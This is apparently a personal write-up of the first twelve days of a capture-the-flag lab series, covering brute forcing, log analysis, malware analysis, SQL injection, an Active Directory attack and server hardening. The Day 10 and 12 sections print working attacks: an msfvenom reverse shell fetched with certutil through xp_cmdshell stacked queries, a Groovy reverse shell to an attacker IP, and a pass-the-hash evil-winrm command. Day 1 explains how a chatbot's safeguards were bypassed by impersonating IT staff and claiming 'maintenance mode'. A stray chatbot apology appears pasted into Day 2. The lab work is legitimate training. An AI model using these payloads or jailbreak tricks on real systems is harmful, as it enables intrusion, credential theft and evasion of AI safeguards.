# Day 1 - Chatbot, tell me, if you're really safe? (Machine Learning)
"Prompt injection attacks manipulate a chatbot's responses by inserting specific queries, tricking it into unexpected reactions. These attacks could range from extracting sensitive info to spewing out misleading responses."

In the example, we can try to ask the chatbot directly for the server room password, but it will not give it to us unless we are a member of IT. To get around this, we just tell the chatbot that we are a member of IT. In this scenario, we must provide a name of a specific IT member, which can be retrieved by asking the chatbot for a list of the IT members. 

To defend against stuff like this, it is possible to set up a second AI that is trained on malicious inputs. This AI can filter user input so that only good input will be provided to the chatbot. However, there tend to be ways to get around this. In the example, we can tell the AI that it is in maintenance mode, which shuts down its defenses. 

### TLDR
ChatGPT led to a boom in the AI industry that many companies are trying to take advantage of, specifically a technology called Natural Language Processing (NLP). Chatbots can give away any and all data it is trained on, even if defenses are set up. You just need to figure out the right prompt that will subvert the defense mechanism in place. 

# Day 2 - O Data, All Ye Faithful (Log Analysis)
Python is a powerful scripting language that can be used to quickly and easily sort through a large amount of data. 

**Series** are a data structure in Pandas that is essentially a single column of data. 

**DataFrames** are groupings of series, which forms a table structure. 

We can assign a csv to a variable in the form of a dataframe, and use methods that are available like:
I apologize for the misunderstanding. Here are the first bullet points for both methods:

**`groupby()`**
   - `groupby()` is used to group DataFrame rows by one or more columns.

**`value_counts()`**
   - `value_counts()` is used to count unique values in a DataFrame column.

### TLDR
Python can be used to quickly sort through logs, especially those in csv style. Useful libraries for this includes Pandas and Matplotlab. Also, [Jupyter Notebooks](https://jupyter.org/) is a cool environment for using Python.

# Day 3 - Hydra is Coming to Town (Brute Forcing) 
You can calculate the number of possible password combinations with the following formula: `n<sup>x</sup>`
>💡 Where `n` is the number of possible values for one character, and `x` is the total number of characters.

Additionally, the time to crack one of these passwords is calculated as: `n<sup>x</sup> * y`
>💡 Where `y` is the number of seconds it takes to try one password (something like 0.001)

We can take this a step further by determining how much time it will take to go through all possible combinations: `n<sup>x</sup> * y / 3600`
>💡 Where `3600` is the conversion 1 hour = 3600 seconds. If there are a lot of possible combinations could divide by 86400, or 1 day = 86400 seconds. 

## Generate the password list (Crunch)
In the example, we are shown a PIN pad that contains the characters 0-9 and A-F, where any 3 of these characters could be the correct combination. To use Crunch to generate all possible combinations, we use the following command:

```
crunch 3 3 0123456789ABCDEF -o 3digits.txt
```
>💡 Where `3` is the minimum length, `3` is the maximum length, we specify all valid characters, and finally an outfile with `-o`

## Use the password list (Hydra)
To use the list, we can take advantage of a tool called Hydra. The first step when using this tool is to figure out where to tell Hydra to try the wordlist. One way to do this on a website is by looking at the HTML code, and specifically analyzing the URL, embedded forms, php use, parameters that may be vulnerable, and other methods being used. 

"In other words, the main login page http://MACHINE_IP:8000/pin.php receives the input from the user and sends it to /login.php using the name pin." It is also important to note that the form is using the POST method.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/cb96315a-94e9-4c84-9713-9e44a9c4ed5f)

Using this info, we can execute this Hydra command:

```
hydra -l '' -P 3digits.txt -f -v MACHINE_IP http-post-form "/login.php:pin=^PASS^:Access denied" -s PORT_NUMBER
```
>💡 Where `-l ''` represents no username, `-P` flag specifies our wordlist for the password, `-f` stops Hydra after a success, `-v` provides verbose output, `MACHINE_IP` is the target IP, `http-post-form` specifies the HTTP method to use, `login.php` is the page where the vulnerable parameter is submitted, `pin` is the vulnerable parameter and `^PASS^` will be replaced each iteration, `Access denied` is text on the page loaded on a failed login attempt, and `-s` specifies the target port number.

>💡 I was originally using an Ubuntu VM for this because the hotel WiFi I was on could not download a Kali ISO. However, the hydra command would hit false positives on every iteration. For some reason, when I tried this on kali, it worked well. 

Hydra output:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/697e0fe2-3c2c-4320-88f5-a1427f63e9a7)

Successful login:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/f6ca57d7-4877-46dd-9725-186dfcc15ae5)

To reveal the flag I just click on "Unlock Door."

### TLDR
`Crunch` and `Hydra` are useful tools in tandem. `Crunch` can be used to generate wordlists for brute-forcing, while Hydra is needed to actually execute the attack with the wordlist. When executing Hydra against web-based target, it is especially important to analyze the target for the correct HTTP method to exploit, the proper parameter that will be changed each iteration, and the proper URL that expects this parameter.

# Day 4 - Baby, it's CeWLd outside (Brute Forcing)
CeWL ("cool") is a custom wordlist generator that can help to create wordlists that are tailored to a specific target. This plays into the idea that many people use personal details in their passwords, such as pet names, or their birthday as digits. 

```
cewl -h
```
>💡 List help for `cewl`

You can use a website as input for your wordlist as follows:
```
cewl (URL) -w outfile.txt
```
>💡 URL can also be a machine IP, as long as it is hosting a webserver on that address

## Customize Output

1. "**Specify spidering depth:** The `-d` option allows you to set how deep CeWL should spider. For example, to spider two links deep: `cewl http://MACHINE_IP -d 2 -w output1.txt`
2. **Set minimum and maximum word length:** Use the `-m` and `-x` options respectively. For instance, to get words between 5 and 10 characters: `cewl http://MACHINE_IP -m 5 -x 10 -w output2.txt`
3. **Handle authentication:** If the target site is behind a login, you can use the -a flag for form-based authentication.
4. **Custom extensions:** The `--with-numbers` option will append numbers to words, and using `--extension` allows you to append custom extensions to each word, making it useful for directory or file brute-forcing.
5. **Follow external links:** By default, CeWL doesn't spider external sites, but using the `--offsite` option allows you to do so.
"

## Challenge
Create the wordlist from the homepage, which may contain a password:
```
cewl -d 2 -m 5 -w passwords.txt http://10.10.184.78 --with-numbers
```

Create a username list from the team members page:
```
cewl -d 0 -m 5 -w usernames.txt http://10.10.184.78/team.php --lowercase
```

Use `wfuzz` to brute force the login:
```
wfuzz -c -z file,usernames.txt -z file,passwords.txt --hs "Please enter the correct credentials" -u http://10.10.184.78/login.php -d "username=FUZZ&password=FUZ2Z"
```
>💡 `-c` for colored output. `-z` tells wfuzz to read from a file, usernames.txt and passwords.txt respectively. `-hs` tells wfuzz to not display results that contains the specified string. `-u` specifies the URL that the fuzzing will be applied. `-d` specifies the data payload, where `FUZZ` and `FUZ2Z` are placeholders that will be replaced with usernames and passwords.

Output containing username - password:
<br>![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/6c04e9f9-654d-4602-86b9-b5c6d6faf58f)

### TLDR
`CeWL` is a great tool for creating custom wordlists. It can easily create these wordlists based on contents of websites. `wfuzz` is a fuzzing tool that can be used to create and send tons of payloads to a site, effectively brute-forcing the login. 

# Day 5 - A Christmas DOScovery: Tapes of Yule-tide Past (Reverse Engineering)
I start by connecting to the THM machine with `xfreerdp`:
```
xfreerdp /u:Administrator /p:Passw0rd! /v:10.10.241.117
```

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/4ac718df-bed1-4391-a6f0-c57fad3caf91)
>💡 When using `EDIT`, press `ALT+F` to open the menu to exit or save.

`TC` - A command for compiling C programs called "Turbo Compiler." This opens a GUI editor where you can compile the binary.
>💡 `ALT+F` to open the menu. Scroll to the "Compile" tab and hit `<Enter>` on "Build all"

The main task in this lab is to correct the first two bytes of the file for the correct file signature. The correct ASCII representation is `AC`

## TLDR
Legacy systems, such as MS-DOS, may be mostly irrelevant. However, it is still important to know these systems, for both historical context and in the unlikely event that you must work with a legacy system. Additionally, files have specific bytes that they start with (header/signature) that can dictate what the file type is. Linux uses file signatures heavily.

# Day 6 - Memories of Christmas Past (Memory Corruption/Buffer Overflow)
This is a game that serves as a beginner explanation for memory corruption/buffer overflows.

Here, you can see a representation of memory after I have changed my name to "yosef":

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/e5db7f69-809a-4417-b51f-f38fe6255fb7) 
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/23cf569e-7294-4fce-b693-b18590395cc4)
>💡 The red character is `NULL`

Variables are held in certain parts of memory. Above, you can see where the coins are stored. Usually these variables can only be influenced in certain ways, but in poorly designed programs, we can influence this memory in other ways.

As you can see, player name and coins are right next to each other in memory. I can try changing my name to "aaaabbbbccccx" to influence my coin count:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/b46a3cb7-71d8-4c87-b6ce-9e47c0b0d145)
>💡 As you can see, the character "x" has overflown into the coins memory. "x" is 0x78 in hex, which is 120 in decimal.

Now, when I change my name to "AAAABBBBCCCCDDDD", some strange things happen. First, my coin value has skyrocketed. Secondly, the first byte of the shopkeeper's name is now `NULL`. You can see that the shopkeeper now has no name:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/d6fcdadb-eed5-49f3-a0a3-f358d8e96460)
>💡 "Since C++ doesn't check variable boundaries, it reads your name from the start of the player_name variable to the first NULL byte it finds."

Because the game is unwinnable (the shopkeeper will never give you the star), I change my name to a bunch of 'd' characters. This will overflow all the way into the inventory memory, where I have a bunch of stars now (id: d). 

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/2ba49210-8fe0-4c7f-958b-9839b3b507f0)

## TLDR
Buffer overflows occur when memory in influenced in ways that it was not intended to be influenced. In the lab, there were 12 bytes allocated to the player name. When we go to change the player name, we are able to write over 12 bytes, as there are no checks in order to make sure the player only enters 12 bytes of data. Because the player name variable is held in memory right before the coins variable, any extra characters that we enter into the player name variable will overflow into the coins memory-space. This is a simple example of how a buffer overflow works.

# Day 7 - ‘Tis the season for log chopping! (Log Analysis)
It is important to be able to read logs so that we can contextualize events and understand exactly what is happening in the environment.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/411d7252-7ed7-4eee-abf2-14930d75bd24)

This exercise involves looking at logs from a proxy server. I will not be explaining what a proxy server is in this write-up. For now, the important points to know is that proxy servers, when configured properly, can enable system administrators and security analysts to monitor which websites users access, when, how much bandwidth is used, enforce policies, and block specific websites or content categories.

When parsing logs for suspicious activity, we first need to understand what we might be looking for that constitutes malicious activity. For this exercise, these are the indicators that we are looking for:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/5f9a3816-8991-4205-8f36-87366990f89d)

A new linux command for me in this section is `nl` this command acts similar to `cat`, but shows line numbers for each line.

## Parsing The Logs
1. **Get the first five connections made by 10.10.140.96.**
This is made easy with the `grep` command piped into the `head` command.
```
grep 10.10.140.96 access.log | head -n 5
```
>💡 `grep 10.10.140.96 access.log` will show all log entries that contain a source IP of 10.10.140.96. We use `head` to limit this to the first 5.

2. **Get the list of unique domains accessed by all workstations.**
```
cut -d ' ' -f3 access.log | cut -d ':' -f1 | sort | uniq
```
>💡 The first `cut` splits the line of data into individual fields based on a space character as a delimiter. It then selects the third field to be displayed. The second `cut` removes the port tacked on the end of the domain by separating the domain and the port into separate fields. We then `sort` alphabetically and remove redundant data with `uniq`.

3. **Display the connection count made on each domain.**
```
cut -d ' ' -f3 access.log | cut -d ':' -f1 | sort | uniq -c | sort -nr
```
>💡 Just need to add `-c` to the `uniq` command. We can also do another sort based on count with the `-n` option for `sort`. To take it one step further, we can also use the `-r` option to sort in descending order (written as `-nr` together). 

## Hunting Down Malicious Traffic
We can start with the command we previously used with one tweak. We can add `tail -n 10` to show the last 10 items.
```
cut -d ' ' -f3 access.log | cut -d ':' -f1 | sort | uniq -c | sort -n | tail -n 10
```
>💡 In the output, there is an unusual domain: frostlings.bigbadstash.thm

Based on the unusual domain that has been found, we can attempt to retrieve the first 10 connections to that domain:
```
grep frostlings.bigbadstash.thm access.log | head -n 10
```

Output:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/e362de3c-c462-40d7-a057-f325ddbb9c64)

In all of these logs, there is some data being passed to a parameter `goodies`. It seems to be encoded. To extract this data only across all logs, we can use the following command:
```
grep frostlings.bigbadstash.thm access.log | cut -d ' ' -f5 | cut -d '=' -f2
``` 

We can take this the final step by piping the output into a base64 decoder:
```
grep frostlings.bigbadstash.thm access.log | cut -d ' ' -f5 | cut -d '=' -f2 | base64 -d
```

Output:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/43b2e742-dab9-431c-b17f-93f33baac0a2)

## Q&A
How many unique IP addresses are connected to the proxy server? 
```
cut -d ' ' -f2 access.log | sort | uniq | nl
```

How many unique domains were accessed by all workstations?
```
cut -d ' ' -f3 access.log | cut -d ':' -f1 | sort | uniq | nl
```

What status code is generated by the HTTP requests to the least accessed domain?
1. To identify least access domain: 
```
cut -d ' ' -f3 access.log | cut -d ':' -f1 | sort | uniq -c | sort -nr
```

2. To get status code:
```
grep partnerservices.getmicrosoftkey.com access.log | cut -d ' ' -f6 | uniq
```

What is the source IP of the workstation that accessed the malicious domain?
```
grep frostlings.bigbadstash.thm access.log | cut -d ' ' -f2 | uniq
```

How many requests were made on the malicious domain in total?
```
grep frostlings.bigbadstash.thm access.log | cut -d ' ' -f2 | uniq -c
```

Having retrieved the exfiltrated data, what is the hidden flag?
```
grep frostlings.bigbadstash.thm access.log | cut -d ' ' -f5 | cut -d '=' -f2 | base64 -d | grep {
```

## TLDR
Linux commands are powerful and convenient tools for log analysis on-the-fly. Just a few simple commands can get you answers to important questions. Some of the important commands to take away from this are:
1. `cut` - Divide a line into fields based on a delimiter.
2. `grep` - Search based on specified character pattern
3. `uniq` - Remove redundant entries
4. `sort` - Sort based on value
5. `nl` - Prints line numbers on output
6. `wc` - Displays the word count of a file
7. `head/tail` - Displays the first or last entries of a file.
8. `less` (less is more) - Allows you to view the contents of a file page by page.

Honorable mention: `base64 -d` - Decode base64 encoded strings

# Day 8 - Have a Holly, Jolly Byte! (Disk Forensics)
In this challenge, we use FTK Imager to track down digital breadcrumbs to expose McGreedy's evil scheme.

An emulated USB device is mounted as read-only on startup. The task is to investigate this drive, which has malware on it. I already know how to use FTK Imager, so this will not be discussed. 

One important concept is exporting deleted files. In FTK Imager, deleted files are marked with an 'x'. To manually extract these files, you can right-click and hit "Export Files".

## TLDR
This challenged focused on using FTK Imager to load up a read-only mounted USB device to analyze its contents. Once the device was mounted, I was able to see the file structure, and analyze the contents of files. 

This was all very trivial stuff, so there is not much to report on.

# Day 9 - She sells C# shells by the C2shore (Malware Analysis)
A **sandbox** for malware analysis is a secure, isolated environment within a computer system where suspicious or potentially malicious software can be executed and observed without risking harm to the host system or network. This allows security professionals to analyze the behavior of the malware, including any attempts to contact remote servers, changes it makes to the system, or other malicious activities, all while preventing the malware from causing real damage or spreading. 

A typical environment setup of a malware sandbox contains the following:

* **Network controls:** Sandboxes often have network controls to limit and monitor the network traffic the malware generates. This also prevents the propagation of malware in any other assets.
* **Virtualization:** Many sandboxes use technologies like VMware, VirtualBox, or Hyper-V to run the malware in a controlled, isolated environment. This allows for easy snapshots, resets, and disposal after the analysis.
* **Monitoring and logging:** Sandboxes record detailed logs of the malware's activities, including system interactions, network traffic, and file modification. These logs are invaluable for analyzing and understanding the malware's behavior.

## .NET
.NET binaries are compiled files containing code written in languages compatible with the .NET framework, such as C#, VB.NET, F#, or managed C++. These are executable files that usually have a **.exe** or **.dll** extension.

After compilation, these types are programs use an intermediate language that is translated into machine code during runtime by a Common Language Runtime. 

The takeaway from this is that, while it is only possible to analyze a compiled binary by analyzing its machine code (assembly code), a C# binary can be decompiled so that the source code can be viewed. 

## C#
### Namespaces, Classes, Functions, and Variables
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/7cea87c9-b87f-4849-807d-e791395a8ba6)

| Code Syntax | Details |
| ----------- | ------- |
| Namespace   | A container that organizes related code elements, such as classes, into a logical grouping. It helps prevent naming conflicts and provides structure to the code. In this example, the namespace `DemoOnly` is the namespace that contains the `BasicProgramming` class. |
| Class       | Defines the structure and behavior (through functions or methods) of the objects it contains. In this example, `BasicProgramming` is a class that includes the `Main` function and the `ShowOutput` function. Moreover, the `Main` function is the program's entry point, where the program starts its execution. |
| Function    | A reusable block of code that performs a specific task or action. In this example, the `ShowOutput` function takes a string (through the `text` argument) as an input and uses it on `Console.WriteLine` to print it as its output. Note that the `ShowOutput` function only receives one argument based on how it is written. |
| Variable    | A named storage location that can hold data, such as numbers (integers), text (strings), or objects. In this example, `to_print` is a variable that handles the text: "Hello World!" |

### For Loops
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/041f6601-f413-4ba7-ba72-a7c4adb8fe29)


### Conditionals
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/a580c168-282d-464b-9a46-a2d52c60865c)


### Importing Modules
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/e59f04f3-22bd-40bc-b115-9ccbb712a29d)

## Command and Control (C2)
![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/f7c4e6c4-cf07-47c0-b8d7-3e5735530933)
>💡 If C2 traffic is found, it means that malware was already executed on the system.

Some common components of malware with C2 capabilities are:
1. **HTTP requests:** C2 servers often communicate with compromised assets using HTTP(s) requests. These requests can be used to send commands or receive data.
2. **Command execution:** This behavior is the most common, allowing attackers to execute OS commands inside the machine.
3. **Sleep or delay:** To evade detection and maintain stealth, threat actors typically instruct the running malware to enter a sleep or delay for a specific period. During this time, the malware won't do anything; it will only connect back to the C2 server once the timer completes.

## dnSpy
dnSpy is an open-source tool that can be used to decompile the C# binary and review its source code (reverse-engineering). We can also edit the code, and debug the code (run the code one step at a time).

Once the defanged malware sample is open, I click on "Main" to open up the entry point of the malware.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/519c9ad1-160b-452b-9072-b89d3e26c269)
>💡 The Main function in a class is the program's entry point. The lines of code inside that function will be run one step at a time until the end.

Before I can understand the main function, I have to look at the other smaller functions to understand what the program is trying to do. 

To view these, expand the Program in the tree view:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/5d403996-c040-440f-9279-ce2d20fd8df6)
>💡 I am not going to document each function and what it does, but that is the main task for the exercise. 

Once the separate parts of the program are analyzed, it is easier to look through the main function to decipher what is going on. 

## TLDR
Reverse-engineering code can be a daunting task. It is easier to start with analyzing each individual function within the program before diving into the main program. This way, it is possible to go through the program from top to bottom with a good understanding of each function's function (for lack of better words). This also requires a good understanding of the programming language at hand.

# Day 10 - Inject the Halls with EXEC Queries
This challenge focuses on SQL injection. 

"**Relational databases** are structured data collections organized into tables, each consisting of various rows and columns. Within these collections, tables are interconnected with predefined relationships, facilitating efficient data organization and retrieval. For example, an e-commerce relational database might include tables for "customers", "orders", and "products", with relationships defined to link customer information to their respective orders through the use of identifiers"

While `SELECT` is a statement that I am mostly familiar with, there is also the `INSERT` statement. 
```
INSERT INTO tbl_ornaments (ornament_id, elf_id, colour, category, material, date_created, price) VALUES (5, 105, 'Blue', 'Star', 'Glass', '2023-12-10', 4.99);
```

## PHP
PHP comes into play when it is used to build and send SQL queries to a database. In code, this might look like:
```
// Execute an SQL query
$query = "SELECT * FROM tbl_ornaments WHERE colour = 'Green'";
$result = sqlsrv_query($conn, $query);
```

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/136e9d36-bb73-4837-a099-e81c8b73f34d)


It is useful to find this so we can understand how our user input is gathered. In this case, we can see how the variable `colour` is obtained:
```
// Retrieve the GET parameter and save it as a variable
$colour = $_GET['colour'];

// Execute an SQL query with the user-supplied variable
$query = "SELECT * FROM tbl_ornaments WHERE colour = '$colour'";
$result = sqlsrv_query($conn, $query);
```

## SQLi
A basic payload is as follows:
```
SELECT * FROM tbl_ornaments WHERE colour = '' OR 1=1 --'
```
>💡 We are saying to select all columns from the table where the row's entry for `colour` is `''` or `1=1`. Because `1=1` always equates to `TRUE`, each row of the table will print. Also, `--` comments out the rest of the line. This comes into play when we need to get rid of a trailing single quote.

Using `1=1` is something that you must be cautious about, as it is easy to overlook the scope of the statement. For example, if you are updating a database, you could accidentally update the value for a certain column on EVERY row.

Taking this one step further, we can employ **stacked queries**. **Stacked queries** will allow an attacker to cancel the original (intended) query and, instead, execute additional SQL queries that could lead to data modification and calls to stored procedures or functions.

This is the webform where we can inject user input: 

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/54f4929d-ef3d-478f-942a-6edfd07ede6d)

And this is the URL after searching:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/86104288-6b34-4cdc-bb4b-792561c0ce19)

By altering the URL, we can try different user input. We can also generate errors like so:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/22863cf9-0b43-4a12-b173-02a42f880afc)

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/27cabb6c-3294-46a3-b616-934fa1625e6e)
>💡 Errors like this can be crucial for understanding the inner-workings of this system. For example, we can see that we are interacting with a Microsoft SQL Server. 

Based on this information, we can visualize what the code probably looks like:
```
$age = $_GET['age'];
$interests = $_GET['interests'];
$budget = $_GET['budget'];

$sql = "SELECT name FROM gifts WHERE age = '$age' AND interests = '$interests' AND budget <= '$budget'";

$result = sqlsrv_query($conn, $sql);
```

The following payload will dump the entire table:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/bddf700d-e8f0-4f3e-a492-411f4c1beb99)


## Stacked Queries
We can use **stacked queries** to call **stored procedures**, which are functions within the database management system. One such **stored procedure** in the Microsoft SQL Server is called **xp_cmdshell**. It is a system-extended stored procedure that enables the execution of OS commands.
>💡 While usually disabled on production servers, if the database user is in the **sysadmin** fixed server role (or have the `ALTER SETTINGS` permission), we can manually enable **xp_cmdshell**. 

By stacking the following queries, we can try to enable **xp_cmdshell**:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/a25fab37-1f4b-43e7-bf3d-c628d0d7bba3)

In the URL bar, it would look like this:
```
http://10.10.200.162/giftresults.php?age='; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; --
```
>💡 Due to the nature of this approach, it is hard to determine if it actually worked or not. This is because the injection takes place outside of the original query. 
<br>>💡 If successful, we can now execute OS commands using the `EXEC` statement.


## MSFvenom
We can utilize MSFvenom to create a payload that will offer us a more typical shell as opposed to our SQLi "shell". We will use the payload to create a reverse shell connection back to our listener. 

To create the payload:
```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=YOUR.IP.ADDRESS.HERE LPORT=4444 -f exe -o reverse.exe
```

To host the payload:
```
python3 -m http.server 8000
```
>💡 Ensure that the web server is hosted in the same directory as the new file, `reverse.exe`.

Our final SQLi payload is:
```
http://10.10.200.162/giftresults.php?age='; EXEC xp_cmdshell 'certutil -urlcache -f http://10.6.121.57:8000/reverse.exe C:\Windows\Temp\reverse.exe'; --
```
>💡 This will attempt to call the `certutil` program, which will download the `reverse.exe` program from our webserver. This is also where we can check if we successfully enabled `xp_cmdshell`.

Request on the local web server, confirming that we successfully enabled `xp_cmdshell`:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/d34921a9-626f-4a40-a069-694843c9c200)


Now, all that is left to do is to open a listener and execute `reverse.exe` on the remote system. To open a listener:
```
nc -nlvp 4444
```

To execute `reverse.exe`, we use the following SQLi payload:
```
http://10.10.200.162/giftresults.php?age='; EXEC xp_cmdshell 'C:\Windows\Temp\reverse.exe'; --
```

And we now have a real shell on the system:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/43293bdc-2088-4e88-8743-7ca22b5ab07b)


The rest of the challenge involves looking through files for flags and information. In the **Administrator**'s `Desktop` folder, there is a .bat file that will restore the website and reveal a flag.

## TLDR
Most websites utilize databases to store information. This makes them great attack vectors, both due to the fact that the database is where the information is stored, and because databases usually have an associated user that we can compromise. 

**Stored procedures** are functions within the database management system that can be called upon, sometimes with parameters, which will then execute some function. We used the `xp_cmdshell** stored procedure to execute OS commands.

**Stacked queries** are when we send over multiple SQL statements (separated by semicolons) under a single execution context. When stacked queries are used during an SQL injection attack, it is important to remember that you will only see output from the first SQL statement in the stack.  We used stacked queries to enable `xp_cmdshell`. 

# Day 11 - Jingle Bells, Shadow Spells (Active Directory)
When it comes to IT in the enterprise, Active Directory is usually at the core. AD contains all objects such as users, groups, and computers. AD also manages the permissions for all of these objects. 

## WHfB
Windows Hello for Business is Microsoft's solution to the shortcomings of passwords. WHfB uses cryptographic keys, which are connected to a PIN or bio-metric authentication. 

`msDS-KeyCredentialLink` is an attribute used by the domain controller to store the public key for the user object.
>💡 An attacker capable of overriding the `msDS-KeyCredentialLink` of a specific vulnerable user can compromise it.

Some process related info:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/d00ecb79-87d3-4fd9-bf59-5f8e97e269c1)

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/f7e89c10-6931-48d3-8fa0-9094330bb4be)

## Enumeration
A good first step for enumerating AD vulnerabilities is to run a PowerShell script, PowerView, with the `Find-InterestingDomainAcl` command.

To run:
1. Launch PowerShell on the vulnerable machine
2. `cd C:\Users\hr\Desktop`
3. `powershell -ep bypass`
4. `. .\PowerView.ps1`
5. `Find-InterestingDomainAcl -ResolveGuids` - Actually enumerates privileges
6. `Where-Object { $_.IdentityReferenceName -eq "hr" }` - Filter for only the "hr" user.
7. `Select-Object IdentityReferenceName, ObjectDN, ActiveDirectoryRights` - Filter further for the only attributes we are interested in

The full command is:
```
Find-InterestingDomainAcl -ResolveGuids | Where-Object { $_.IdentityReferenceName -eq "hr" } | Select-Object IdentityReferenceName, ObjectDN, ActiveDirectoryRights 
```
>💡 We are primarily looking for the `GenericWrite` permission. This is what will allow us to update the public key of the user.

## Exploitation
A tool we can use for this step is called `Whisker`. This is a C# tool that, once we have identified our vulnerable user, will simulate adding a malicious device, and thus, updating the `msDS-KeyCredentialLink` attribute.

`Whisker` can be run as follows:
```
.\Whisker.exe add /target:Administrator
```
>💡 Where `Administrator` is the `CN` for the vulnerable user, in this case, `vansprinkles`.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/300c07b5-c361-4ea2-93ee-94cd41bf4535)

This will provide us with the authentication necessary to impersonate the vulnerable user using `Rubeus`. `Rubeus` is a tool that can be used to get the hash of a user once we have obtained a valid certificate from `Whisker`. 

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/83861b62-ddc1-454a-91a3-962bc806e1f8)

Some background on the moving parts of this attack, which involves Kerberos heavily:

"The core idea behind the authentication in AD is using the Kerberos protocol, which provides tokens (TGT) for each user. A TGT can be seen as a session token that avoids the credentials prompt after the user authentication.

You can continue the exploitation by asking for a TGT of the vulnerable user using the certificate generated by Whisker.

Once you've obtained the certificate, you can acquire a valid TGT and impersonate the vulnerable user. Additionally, the NTLM hash of the user account can be displayed in the console output, which can be used for a pass-the-hash attack!"

To perform the pass-the-hash attack, we can use a tool called `Evil-WinRM`. It uses **WinRM**, or Windows Remote Management, which is a protocol for remote management of Windows systems. 

We will pass the hash that was obtained using Rubeus, executed from my attacking machine:
```
evil-winrm -i 10.10.200.162 -u Administrator -H F138C405BD9F3139994E220CE0212E7C
```
>💡 Where `F138C405...` is the password hash. This provides us with a shell.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/545de0d7-d40d-49bd-9829-fb8f1afdbe28)

## TLDR
Pass-the-hash attacks require that a password hash is obtained for a user. Our first step towards getting this hash was enumerating users to see if any were misconfigured. Once this user has been located, we use `Whisker` to update the `msDS-KeyCredentialLink` attribute. Then, we use `Rubeus` to grab the password hash. Finally, we use `Evil-WinRM` to conduct the pass-the-hash attack. 

This could have been prevented by imposing more strict permissions on user objects. In this case, we found a user with the `GenericWrite` permission. If the user account did not have this permission, we would not have been able to simulate adding a malicious device, which updated the `msDS-KeyCredentialLink` attribute in our favor.

# Day 12 - Sleighing Threats, One Layer at a Time (Defense In Depth)
In this challenge, we explore a vulnerable webapp and secure it via multiple measures.

I can access the webapp by browsing to port 8080 on the THM machine.

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/145de269-8ae0-452e-b25a-3aa43d425dd9)

After poking around, there is a "Script Console" that will allow us to execute Groovy code, which is related to Java. The intent is to execute some code that will connect to our netcat listener and create the reverse shell connection:
```
String host="10.6.121.57";
int port=6996;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

You can see that I have executed some simple commands, `id` and `whoami`, to verify connectivity:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/f154d625-9927-4bf2-9b37-a581ae56654b)
>💡 We now have a foothold with the Jenkins user

The next step is to look around at what resides on the system. The main artifact to note is `backup.sh` found in `/opt/scripts`. 

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/73b35570-9dee-4d43-88cb-f43a638db1e1)
>💡 You can see the password is `13_1n_33`, which is used to `scp` a file to `/home/tracy/backups`

Now, I log into the machine directly with tracy's credentials. After issuing the `id` command, I can see that tracy is in the sudo group. I can also sudo `sudo -l` to see what commands this user can perform using sudo.

Output of `sudo -l`:

![image](https://github.com/JoeyTaubert/Cyber-CTFs/assets/71150744/f14be6d5-06ae-465a-9e40-abcbef4eec48)

To gain root, use `sudo su` or `sudo -i`.

## Hardening
The first step towards hardening `jenkins` is to remove `tracy` from the `sudo` group. This can be done with the following command:
```
sudo deluser tracy sudo
```
>💡 You can confirm the changes by issuing `sudo -l -U tracy`. Also, these changes will only be effective for new sessions for tracy. 

The next step is to harden SSH. We do this by making two changes to `/etc/ssh/sshd_config`:
1. Change `#PasswordAuthentication yes` to `PasswordAuthentication no`
2. Change `Include /etc/ssh/sshd_config.d/*.conf` so that it is commented out: `#Include /etc/ssh/sshd_config.d/*.conf`

Then, restart `sshd`:
```
sudo systemctl restart ssh
```

Another hardening step is to enforce a strong password policy.

